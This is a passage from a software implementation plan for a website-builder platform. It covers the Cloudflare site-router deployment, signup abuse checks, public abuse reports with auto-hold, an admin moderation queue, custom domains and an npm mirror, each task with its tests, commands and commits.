  const r = await SELF.fetch('https://free1.vbsite.test/assets/a.js');
  expect(await r.text()).toBe('x');
});
it('writes one analytics point per HTML page view', async () => {
  const spy = vi.spyOn(env.VISITS, 'writeDataPoint');
  await SELF.fetch('https://free1.vbsite.test/'); await SELF.fetch('https://free1.vbsite.test/assets/a.js');
  expect(spy).toHaveBeenCalledTimes(1);
  expect(spy.mock.calls[0][0]).toMatchObject({ indexes: [S] });
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/site-router test finalize`
Expected: FAIL.

- [ ] **Step 3: Implement and wire `finalizeHtml`** into `handleRequest` step 6. A response is HTML when `content-type` starts with `text/html`.

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/site-router test`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add apps/site-router
git commit -m "feat(site-router): add free-plan badge, CSP and visit counting"
```

---

### Task 14: Site router deploy, preview frame upload, Public Suffix List

**Files:**
- Modify: `apps/site-router/wrangler.jsonc`
- Create: `.github/workflows/deploy-site-router.yml`, `docs/ops/public-suffix-list.md`, `docs/ops/cloudflare-setup.md`
- Test: `apps/site-router/test/config.test.ts`

**Interfaces:**
- Consumes: the preview `frame.html` produced in Phase 1. This plan assumes it lives at `apps/web/preview-frame/dist/frame.html`. If Phase 1 placed it elsewhere, use that path in the workflow below.
- Produces: production Worker `vb-site-router` and the uploaded `_preview/frame.html`.

`wrangler.jsonc` (exact keys): `name: "vb-site-router"`, `main: "src/index.ts"`, `compatibility_date: "2026-12-01"`, `routes: [{ "pattern": "*/*", "zone_name": "vbsite.app" }]` (one zone-wide route, so `*.vbsite.app` and Cloudflare for SaaS custom hostnames both reach the Worker), `r2_buckets: [{ binding: "SITES", bucket_name: "vb-sites" }]`, `kv_namespaces: [{ binding: "HOSTS", id: "<filled from docs/ops/cloudflare-setup.md>" }]`, `analytics_engine_datasets: [{ binding: "VISITS", dataset: "vb_visits" }]`, `vars: { ROOT_DOMAIN: "vbsite.app", PREVIEW_HOST: "preview.vbsite.app", WEB_URL: "https://virtuosobuild.com" }`, `observability: { enabled: true }`.

- [ ] **Step 1: Write the failing test**

```ts
it('wrangler config binds the names the handler uses', () => {
  const cfg = parseJsonc(readFileSync('wrangler.jsonc', 'utf8'));
  expect(cfg.r2_buckets[0]).toEqual({ binding: 'SITES', bucket_name: 'vb-sites' });
  expect(cfg.kv_namespaces[0].binding).toBe('HOSTS');
  expect(cfg.analytics_engine_datasets[0]).toEqual({ binding: 'VISITS', dataset: 'vb_visits' });
  expect(cfg.routes).toEqual([{ pattern: '*/*', zone_name: 'vbsite.app' }]);
  expect(cfg.vars.PREVIEW_HOST).toBe('preview.vbsite.app');
});
```

- [ ] **Step 2: Run test to verify it fails**

Run: `pnpm --filter @vb/site-router test config`
Expected: FAIL (the config from Task 12 has test values or is missing routes).

- [ ] **Step 3: Write the config, workflow and ops docs.**
  - The workflow runs on `push` to `main` with paths `apps/site-router/**` and the frame file. Steps: checkout → pnpm setup → `pnpm install --frozen-lockfile` → `pnpm --filter @vb/site-router test` → `cloudflare/wrangler-action@v3` with `workingDirectory: apps/site-router`, `command: deploy` → a second wrangler-action step with `command: r2 object put vb-sites/_preview/frame.html --file=../../apps/web/preview-frame/dist/frame.html --content-type=text/html --remote`. Secrets: `CLOUDFLARE_API_TOKEN`, `CLOUDFLARE_ACCOUNT_ID`.
  - `docs/ops/cloudflare-setup.md`: create zone `vbsite.app`, R2 buckets `vb-sites` and `vb-cdn` (public, custom domain `cdn.virtuosobuild.com`), KV namespace `vb-hosts`, R2 API token (Object Read & Write on `vb-sites` and `vb-cdn`), API token scopes (Zone:SSL and Certificates:Edit, Zone:Custom Hostnames:Edit, Account:Workers KV:Edit, Account:Analytics:Read), Cloudflare for SaaS on `vbsite.app` with fallback origin `cname.vbsite.app` (proxied AAAA `100::`), Turnstile widget for `virtuosobuild.com`, and where each value goes on the OVH server (`/docker/virtuosobuild/app.env`, spec section 20).
  - `docs/ops/public-suffix-list.md`, a checklist: (1) add TXT `_psl.vbsite.app` with the PR URL; (2) open a PR to `publicsuffix/list` adding `vbsite.app` to the PRIVATE section with the owner contact and reason; (3) keep the TXT record in place for as long as the entry exists; (4) after merge, confirm with `curl -s https://publicsuffix.org/list/public_suffix_list.dat | grep -x vbsite.app`; (5) note that browsers pick it up over several weeks, so submit at the start of Phase 3.

- [ ] **Step 4: Run tests and a dry-run deploy**

Run: `pnpm --filter @vb/site-router test && pnpm --filter @vb/site-router exec wrangler deploy --dry-run --outdir dist`
Expected: tests PASS. The dry run prints the bindings `SITES`, `HOSTS` and `VISITS` and exits 0.

- [ ] **Step 5: Commit**

```bash
git add apps/site-router .github/workflows/deploy-site-router.yml docs/ops
git commit -m "chore(site-router): add production wrangler config, deploy workflow and ops checklists"
```

---

### Task 15: Signup checks (Turnstile, disposable email, IP limit) and bans

**Files:**
- Create: `packages/abuse/src/signup.ts`; Modify: `packages/abuse/src/index.ts`
- Create: `apps/web/src/server/ip.ts`, `apps/web/src/server/turnstile.ts`
- Modify: `packages/auth/src/create-auth.ts` (adds optional `signupGuard` dep and the ban check), `apps/web/src/server/deps.ts`, `apps/web/src/app/(auth)/signup/page.tsx` (Turnstile widget)
- Test: `packages/abuse/src/signup.test.ts`, `packages/auth/src/ban.test.ts`, `apps/web/src/server/ip.test.ts`

**Interfaces:**
- Consumes: `rateLimit`, `createRedis('memory://')` (`@vb/db`).
- Produces:
  - `isDisposableEmail(email: string): boolean` — checks the domain and each parent domain (`a.b.mailinator.com` → `b.mailinator.com` → `mailinator.com`) against the set from `disposable-email-domains`.
  - `checkSignup` (spec 8.8). Order: Turnstile → disposable → `rateLimit(redis, 'signup:ip:' + ipHash, 3, 86400)`.
  - `clientIp(headers: Headers): string` — first value of `cf-connecting-ip`, then the first entry of `x-forwarded-for`, then `'0.0.0.0'`.
  - `hashIp(ip: string, salt: string): string` — sha256 hex of `ip + salt`.
  - `verifyTurnstile(token: string, ip: string): Promise<boolean>` — POSTs form data `secret`, `response`, `remoteip` to `https://challenges.cloudflare.com/turnstile/v0/siteverify` and returns `json.success === true`. An empty token returns `false` without a request.
  - `createAuth` deps gain `signupGuard?: (args: { email: string; request: Request }) => Promise<void>`. It runs in a Better Auth `hooks.before` matcher for path `/sign-up/email`, and throws `APIError('FORBIDDEN', { message })` with these messages: `disposable_email` → "Please use a permanent email address.", `ip_rate_limited` → "Too many sign-ups from your network. Try again tomorrow.", `turnstile_failed` → "Please complete the security check." The Turnstile token comes from header `x-turnstile-token`. Google sign-ups skip Turnstile but still go through the disposable and IP checks, through `databaseHooks.user.create.before`.
  - `createAuth` adds `databaseHooks.session.create.before`: if `user.banned_at` is not null, return `false` (no session is created). On signup it writes `user.signup_ip_hash`.
  - `apps/web` wires `signupGuard` with `checkSignup` + `verifyTurnstile` + `hashIp(clientIp(request.headers), IP_HASH_SALT)`.

- [ ] **Step 1: Write the failing tests**

```ts
// signup.test.ts
it('blocks disposable domains including subdomains', () => {
  expect(isDisposableEmail('a@mailinator.com')).toBe(true);
  expect(isDisposableEmail('a@x.mailinator.com')).toBe(true);
  expect(isDisposableEmail('a@gmail.com')).toBe(false);
});
it('fails turnstile before anything else', async () => {
  const r = await checkSignup({ email: 'a@mailinator.com', ipHash: 'h', turnstileToken: '' }, { redis, verifyTurnstile: async () => false });
  expect(r).toEqual({ ok: false, reason: 'turnstile_failed' });
});
it('allows 3 signups per ip hash per day then blocks', async () => {
  const ok = { redis, verifyTurnstile: async () => true };
  for (let i = 0; i < 3; i++) expect((await checkSignup({ email: `u${i}@gmail.com`, ipHash: 'h1', turnstileToken: 't' }, ok)).ok).toBe(true);
  expect(await checkSignup({ email: 'u4@gmail.com', ipHash: 'h1', turnstileToken: 't' }, ok)).toEqual({ ok: false, reason: 'ip_rate_limited' });
});
// ban.test.ts
it('banned user cannot sign in', async () => {
  await auth.api.signUpEmail({ body: { email: 'b@ex.com', password: 'pw-123456789', name: 'B' } });
  await db.update(schema.user).set({ bannedAt: new Date() }).where(eq(schema.user.email, 'b@ex.com'));
  await expect(auth.api.signInEmail({ body: { email: 'b@ex.com', password: 'pw-123456789' } })).rejects.toThrow();
});
// ip.test.ts
it('prefers cf-connecting-ip then first x-forwarded-for', () => {
  expect(clientIp(new Headers({ 'cf-connecting-ip': '1.1.1.1', 'x-forwarded-for': '2.2.2.2' }))).toBe('1.1.1.1');
  expect(clientIp(new Headers({ 'x-forwarded-for': '2.2.2.2, 3.3.3.3' }))).toBe('2.2.2.2');
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/abuse test signup && pnpm --filter @vb/auth test ban && pnpm --filter @vb/web test ip`
Expected: FAIL.

- [ ] **Step 3: Implement.** Add `@marsidev/react-turnstile` to the signup page with `TURNSTILE_SITE_KEY`, and send the token in the `x-turnstile-token` header on the Better Auth client `signUp.email` call (`fetchOptions.headers`).

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/abuse test && pnpm --filter @vb/auth test && pnpm --filter @vb/web test`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add packages/abuse packages/auth apps/web pnpm-lock.yaml
git commit -m "feat(auth): add signup abuse checks and banned-user sign-in block"
```

---

### Task 16: Abuse report form and auto-hold

**Files:**
- Create: `apps/web/src/server/moderation/reports.ts`, `apps/web/src/app/api/reports/route.ts`, `apps/web/src/app/report/page.tsx`
- Test: `apps/web/src/server/moderation/reports.test.ts`

**Interfaces:**
- Consumes: `rateLimit`, `syncSiteHosts`, `verifyTurnstile`, `hashIp`, `clientIp`.
- Produces:
  - `findSiteByHost(db: Db, host: string, rootDomain: string): Promise<SiteRow | null>` — `<sub>.<rootDomain>` maps to `sites.subdomain`. Anything else maps through `custom_domains.hostname` with status `active`.
  - `createReport(deps: { db: Db; cf: Cf; redis: Redis; rootDomain: string }, args: { host: string; reason: ReportReason; details: string; ipHash: string; now?: Date }): Promise<{ reportId: string; autoHeld: boolean }>` — throws `NotFoundError` for an unknown host and `RateLimitedError` (HTTP 429, added to `http.ts`) after 5 per IP hash per 24 hours. `details` is trimmed and cut to 2,000 characters.
  - `maybeAutoHold(deps, siteId: string, now: Date): Promise<boolean>` — counts distinct `reporter_ip_hash` in `abuse_reports` for the site with `created_at > now - 24h` and `resolved_at IS NULL`. If the count is 3 or more, the workspace plan is `free`, and the site status is `live`: set the site to `held`, call `syncSiteHosts`, and return `true`.
  - `POST /api/reports` body `{ host, reason, details, turnstileToken }` → `201 { ok: true }`.
  - `/report?host=` page: a form with the host (read-only), a reason select (the 5 reasons in spec 7.6), a details textarea, and Turnstile. Success state: "Thanks. We'll look at this site soon."

- [ ] **Step 1: Write the failing tests**

```ts
it('auto-holds a free site after 3 distinct reporters in 24h', async () => {
  for (const ip of ['a', 'b']) expect((await createReport(deps, { host: 'acme.vbsite.test', reason: 'phishing', details: '', ipHash: ip })).autoHeld).toBe(false);
  expect((await createReport(deps, { host: 'acme.vbsite.test', reason: 'phishing', details: '', ipHash: 'c' })).autoHeld).toBe(true);
  expect((await getSite(db, siteId)).status).toBe('held');
  expect(kvEntries['acme.vbsite.test'].status).toBe('held');
});
it('same reporter three times does not auto-hold', async () => { /* ipHash 'a' x3 → false */ });
it('never auto-holds paid sites', async () => { /* workspace plan pro → false, status stays live */ });
it('resolves custom domain hosts', async () => { /* active www.a.com → site found; pending → NotFoundError */ });
it('rate limits 5 reports per ip per day', async () => { /* 6th throws RateLimitedError */ });
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/web test moderation/reports`
Expected: FAIL.

- [ ] **Step 3: Implement the module, route and page.**

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/web test moderation/reports`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add apps/web
git commit -m "feat(web): add public abuse reports with auto-hold"
```

---

### Task 17: Admin moderation queue (approve, block, unblock, ban)

**Files:**
- Create: `apps/web/src/server/moderation/actions.ts`, `apps/web/src/app/admin/moderation/page.tsx`, `apps/web/src/app/api/admin/moderation/deploys/[deployId]/approve/route.ts`, `apps/web/src/app/api/admin/moderation/sites/[siteId]/block/route.ts`, `apps/web/src/app/api/admin/moderation/sites/[siteId]/unblock/route.ts`
- Create: `apps/web/src/server/admin.ts` (`requireAdmin()`) unless Phase 2 already created it
- Test: `apps/web/src/server/moderation/actions.test.ts`

**Interfaces:**
- Consumes: `activateDeploy`, `syncSiteHosts`, `templates`, `Mailer`.
- Produces:
  - `listModerationQueue(db: Db): Promise<QueueItem[]>` — held deploys (with `scan_result`) and sites with unresolved reports, newest first. `QueueItem = { siteId; subdomain; workspaceId; ownerEmail; plan; siteStatus; heldDeploy: { id; createdAt; scan: ScanResult & { textExcerpt: string } } | null; reports: { reason; details; createdAt }[] }`.
  - `approveDeploy(deps, args: { adminUserId: string; deployId: string; note: string }): Promise<void>` — the deploy must be `held` (else `ConflictError`). Calls `activateDeploy`, and if the site was `held` with no live deploy, `activateDeploy` sets it to `live`. If the site was `held` from auto-hold with an existing live deploy and no held deploy, the caller uses `unblockSite` instead. Resolves open reports with `resolution: 'approved'` and writes `moderation_actions` (`approve`).
  - `blockSite(deps, args: { adminUserId; siteId; note: string; banOwner: boolean }): Promise<void>` — site → `blocked`, any held deploy → `blocked`, `syncSiteHosts`, resolve reports (`blocked`), `moderation_actions` (`block`), email the owner `deployBlocked`. With `banOwner`: set `user.banned_at = now()` on the workspace owner, delete their `session` rows, set every other site in workspaces they own to `unpublished`, and `syncSiteHosts` for each.
  - `unblockSite(deps, args: { adminUserId; siteId; note }): Promise<void>` — site → `live` if `live_deploy_id` is set, else `draft`. Then `syncSiteHosts`, resolve reports (`unblocked`), `moderation_actions` (`unblock`).
  - Every admin route calls `requireAdmin()` (`user.role === 'admin'`, else `ForbiddenError`).
  - Page: a table of `QueueItem`s showing rule chips, the classifier label, confidence and reason, a `textExcerpt` preview (rendered as plain text in a `<pre>`, never as HTML), report reasons, and Approve, Block, Block + ban owner (with confirm) and Unblock buttons, each with a required note field.

- [ ] **Step 1: Write the failing tests**

```ts
it('approve activates a held first deploy', async () => {
  await approveDeploy(deps, { adminUserId, deployId: held, note: 'ok' });
  expect(await getSite(db, siteId)).toMatchObject({ status: 'live', liveDeployId: held });
  expect(await lastAction(db, siteId)).toMatchObject({ action: 'approve', note: 'ok' });
});
it('approve rejects non-held deploys', async () => { await expect(approveDeploy(deps, { adminUserId, deployId: liveId, note: '' })).rejects.toBeInstanceOf(ConflictError); });
it('block with ban unpublishes every owner site and kills sessions', async () => {
  await blockSite(deps, { adminUserId, siteId, note: 'phish', banOwner: true });
  expect((await getSite(db, siteId)).status).toBe('blocked');
  expect((await getSite(db, otherSiteId)).status).toBe('unpublished');
  expect(await sessionsFor(db, ownerId)).toHaveLength(0);
  expect(kvDeleted).toContain(`${otherSub}.vbsite.test`);
  expect(kvEntries[`${sub}.vbsite.test`].status).toBe('blocked');
});
it('unblock restores live when a live deploy exists', async () => { /* status live, kv live */ });
it('non-admin gets 403 from the approve route', async () => { /* call route handler with a user session role 'user' → 403 */ });
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/web test moderation/actions`
Expected: FAIL.

- [ ] **Step 3: Implement the actions, routes and page.**

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/web test moderation`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add apps/web
git commit -m "feat(admin): add moderation queue with approve, block, unblock and ban"
```

---

### Task 18: Custom domains (API, polling job, UI)

**Files:**
- Create: `apps/web/src/server/sites/domains.ts`, `apps/web/src/app/api/sites/[siteId]/domains/route.ts`, `apps/web/src/app/api/sites/[siteId]/domains/[domainId]/route.ts`, `apps/web/src/components/domains/domains-panel.tsx`
- Create: `apps/worker/src/jobs/domains-poll.ts`; Modify: `apps/worker/src/jobs/index.ts`
- Test: `apps/web/src/server/sites/domains.test.ts`, `apps/worker/src/jobs/domains-poll.test.ts`, `apps/web/src/components/domains/domains-panel.test.tsx`

**Interfaces:**
- Consumes: `assertCan(plan, { kind: 'customDomain' })`, `Cf`, `syncSiteHosts`, `templates.domainActive`.
- Produces:
  - `normalizeHostname(input: string): { ok: true; value: string } | { ok: false; reason: 'format' | 'reserved_domain' }` — trim, lowercase, strip `http(s)://`, any path, and one trailing dot. Each label must match `^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?$`, with at least 2 labels and a total length of 253 or less. A name ending in `.<SITES_ROOT_DOMAIN>`, `virtuosobuild.com`, or equal to either → `reserved_domain`.
  - `addDomain(deps: { db; cf }, args: { workspace; siteId; hostname }): Promise<{ id; hostname; status: 'pending'; cname: string; verification: unknown }>` — `assertCan` customDomain. The site must belong to the workspace. One non-removed domain per site (else `ConflictError`). A hostname held by another site → `ConflictError`. Calls `cf.customHostnames.create` and stores `cf_custom_hostname_id` and `verification`. `cname` is `cname.<SITES_ROOT_DOMAIN>`.
  - `removeDomain(deps, args: { workspace; siteId; domainId }): Promise<void>` — `cf.customHostnames.delete`, `cf.kv.deleteHost(hostname)`, status → `removed`.
  - `GET /api/sites/:siteId/domains`, `POST` `{ hostname }`, `DELETE /api/sites/:siteId/domains/:domainId`.
  - `runDomainsPoll(deps: WorkerDeps, now?: Date): Promise<{ checked: number; activated: number; failed: number }>` — handles every `pending` domain. `created_at < now - 72h` → `failed`. Otherwise `cf.customHostnames.get`: `active` → status `active`, `syncSiteHosts`, email the owner `domainActive`; `failed` → `failed`; `pending` → store the new `verification`. Scheduled with `boss.schedule(JOBS.domainsPoll, '*/2 * * * *')`.
  - `<DomainsPanel siteId={string} plan={PlanId} />` — free plan: a locked state that opens the upgrade dialog (`custom_domain_locked`). Paid: a hostname input, then a DNS table (Type `CNAME`, Name = the host label, Target `cname.vbsite.app`) with copy buttons, a status badge, and a Remove button. For apex domains (2 labels) it shows: "Most DNS providers can't point a root domain with CNAME. Use www.yourdomain.com, or turn on CNAME flattening / ALIAS records with your provider." It refreshes the list every 10 seconds while any domain is `pending`.

- [ ] **Step 1: Write the failing tests**

```ts
it.each([
  ['WWW.Example.com.', 'www.example.com'], ['https://shop.example.co.uk/path', 'shop.example.co.uk'],
])('normalizes hostname before insert: %s', (i, v) => expect(normalizeHostname(i)).toEqual({ ok: true, value: v }));
it.each([['localhost', 'format'], ['a..b.com', 'format'], ['x.vbsite.app', 'reserved_domain'], ['virtuosobuild.com', 'reserved_domain']])(
  'rejects %s', (i, r) => expect(normalizeHostname(i)).toMatchObject({ ok: false, reason: r }));
it('free plan cannot add a domain', async () => {
  await expect(addDomain(deps, { workspace: freeWs, siteId, hostname: 'www.a.com' })).rejects.toMatchObject({ code: 'custom_domain_locked' });
});
it('creates cloudflare custom hostname and returns cname target', async () => {
  const r = await addDomain(deps, { workspace: proWs, siteId, hostname: 'www.a.com' });
  expect(r).toMatchObject({ hostname: 'www.a.com', status: 'pending', cname: 'cname.vbsite.test' });
});
it('second domain on same site conflicts', async () => { /* ConflictError */ });

// domains-poll.test.ts
it('activates, syncs KV and emails owner', async () => {
  cfFake.customHostnameStatus = 'active';
  expect(await runDomainsPoll(deps)).toEqual({ checked: 1, activated: 1, failed: 0 });
  expect(kvEntries['www.a.com']).toMatchObject({ status: 'live' });
  expect(mailer.sent[0].subject).toBe('www.a.com is live');
});
it('fails domains pending over 72 hours without calling cloudflare', async () => { /* created_at = now - 73h → failed, cf.get not called */ });
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/web test domains && pnpm --filter @vb/worker test domains-poll`
Expected: FAIL.

- [ ] **Step 3: Implement the server module, routes, job and panel.** Mount `DomainsPanel` in the project settings page from Phase 1 (`apps/web/src/app/p/[projectId]/settings/page.tsx`), under a "Domains" heading shown when the project has a site.

- [ ] **Step 4: Run tests to verify they pass**

Run: `pnpm --filter @vb/web test && pnpm --filter @vb/worker test`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add apps/web apps/worker
git commit -m "feat(domains): add custom domains with Cloudflare for SaaS and polling"
```

---

### Task 19: Sleeping free sites and the npm mirror

**Files:**
- Create: `apps/worker/src/jobs/sites-sleep.ts`; Modify: `apps/worker/src/jobs/index.ts`
- Create: `packages/template/src/npm-url.ts`, `packages/template/scripts/mirror-npm.ts`; Modify: `packages/template/src/index.ts` (`previewImportMap` uses `npmUrl`), the Phase 1 preview worker that calls `previewImportMap` (passes `process.env.NEXT_PUBLIC_NPM_CDN_BASE`)
- Test: `apps/worker/src/jobs/sites-sleep.test.ts`, `packages/template/src/npm-url.test.ts`

**Interfaces:**
- Consumes: `cf.analytics.visitsSince`, `syncSiteHosts`, `DEPENDENCIES`, `esmShUrl`.
- Produces:
  - `runSitesSleep(deps: WorkerDeps, now?: Date): Promise<{ checked: number; slept: number }>` — selects sites where `status = 'live'`, the workspace plan is `free`, and `sites.created_at < now - 30 days`. Asks `visitsSince(ids, now - 30 days)` in batches of 100. Zero visits → `sleeping` + `syncSiteHosts`. More than zero → `last_visit_at = now`. Scheduled with `boss.schedule(JOBS.sitesSleep, '17 3 * * *')`.
  - `IMPORT_SUBPATHS: Record<string, string[]>` — `{ react: ['jsx-runtime', 'jsx-dev-runtime'], 'react-dom': ['client'] }` plus any subpath the Phase 1 template imports.
  - `npmUrl(base: string, name: string, version: string, subpath?: string): string` — if `base` is `https://esm.sh`, returns `esmShUrl(name, version)` with `/${subpath}` inserted before the query when `subpath` is set. Otherwise returns `${base}/${name}@${version}/${subpath ?? 'index'}.js`.
  - `previewImportMap(extraDeps, opts?: { cdnBase?: string })` — `cdnBase` defaults to `https://esm.sh`. Produces an entry for every dependency and every `IMPORT_SUBPATHS` entry (`"react/jsx-runtime"`). This is a small addition to spec 8.5.
  - `mirror-npm.ts` (run by hand or in CI after a dependency bump): for each dependency and subpath, esbuild-bundles `name[/subpath]` from `apps/worker/build-deps/node_modules` as `format: 'esm', platform: 'browser', minify: true`, with every other allowlisted name and subpath marked `external`. Uploads to R2 bucket `vb-cdn` at key `npm/<name>@<version>/<subpath ?? 'index'>.js` with `cache-control: public, max-age=31536000, immutable`, through `createCf`-style signing (`createR2` from Task 2 with `r2Bucket: 'vb-cdn'`). Prints a summary line per file.

- [ ] **Step 1: Write the failing tests**

```ts
// sites-sleep.test.ts
it('sleeps old free sites with zero visits and leaves others', async () => {
  // A: free, created 40d ago, 0 visits → sleeping ; B: free, 40d, 5 visits → live ; C: free, 10d, 0 → live ; D: pro, 40d, 0 → live
  expect(await runSitesSleep(deps, NOW)).toEqual({ checked: 2, slept: 1 });
  expect((await getSite(db, A)).status).toBe('sleeping');
  expect(kvEntries[`${subA}.vbsite.test`].status).toBe('sleeping');
});
// npm-url.test.ts
it('builds esm.sh and mirror urls', () => {
  expect(npmUrl('https://esm.sh', 'react', '19.2.0')).toBe(esmShUrl('react', '19.2.0'));
  expect(npmUrl('https://esm.sh', 'react', '19.2.0', 'jsx-runtime')).toBe('https://esm.sh/react@19.2.0/jsx-runtime?target=es2022');
  expect(npmUrl('https://cdn.virtuosobuild.com/npm', 'react-dom', '19.2.0', 'client')).toBe('https://cdn.virtuosobuild.com/npm/react-dom@19.2.0/client.js');
});
it('import map has subpath entries for the chosen base', () => {
  const m = previewImportMap({}, { cdnBase: 'https://cdn.virtuosobuild.com/npm' });
  expect(m.imports['react/jsx-runtime']).toMatch(/^https:\/\/cdn\.virtuosobuild\.com\/npm\/react@[^/]+\/jsx-runtime\.js$/);
});
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `pnpm --filter @vb/worker test sites-sleep && pnpm --filter @vb/template test npm-url`
Expected: FAIL.

- [ ] **Step 3: Implement the job, `npm-url.ts` and `mirror-npm.ts`.** Add the script `"mirror:npm": "tsx scripts/mirror-npm.ts"` to `@vb/template` and `NEXT_PUBLIC_NPM_CDN_BASE` to `.env.example` (default `https://esm.sh`).

- [ ] **Step 4: Run tests, then mirror once against a staging bucket**

Run: `pnpm --filter @vb/worker test && pnpm --filter @vb/template test`
Expected: PASS.
Run (with staging R2 credentials in env): `pnpm --filter @vb/template mirror:npm`
Expected: one `uploaded npm/<name>@<version>/<file>.js` line per dependency and subpath. Opening the editor with `NEXT_PUBLIC_NPM_CDN_BASE=https://cdn.virtuosobuild.com/npm` renders the template preview with no console errors.

- [ ] **Step 5: Commit**

```bash
git add apps/worker packages/template apps/web .env.example
git commit -m "feat: sleep idle free sites and add self-hosted npm mirror for previews"
```

---

## Phase exit check

- [ ] `pnpm turbo typecheck test build` passes.
- [ ] Staging walkthrough: sign up (Turnstile shown), verify email, build the template, publish to `test1.vbsite.app` → live with the badge and the free CSP header. A page with a PayPal title and a password input → held, admin email received, approve from `/admin/moderation` → live. Upgrade to Starter → badge gone after republish or `syncWorkspaceSites`. Add `www.<test domain>` → active within minutes. Three reports from three IPs on a free site → "under review" page.
- [ ] PSL PR is open, and the `_psl` TXT record is in place.
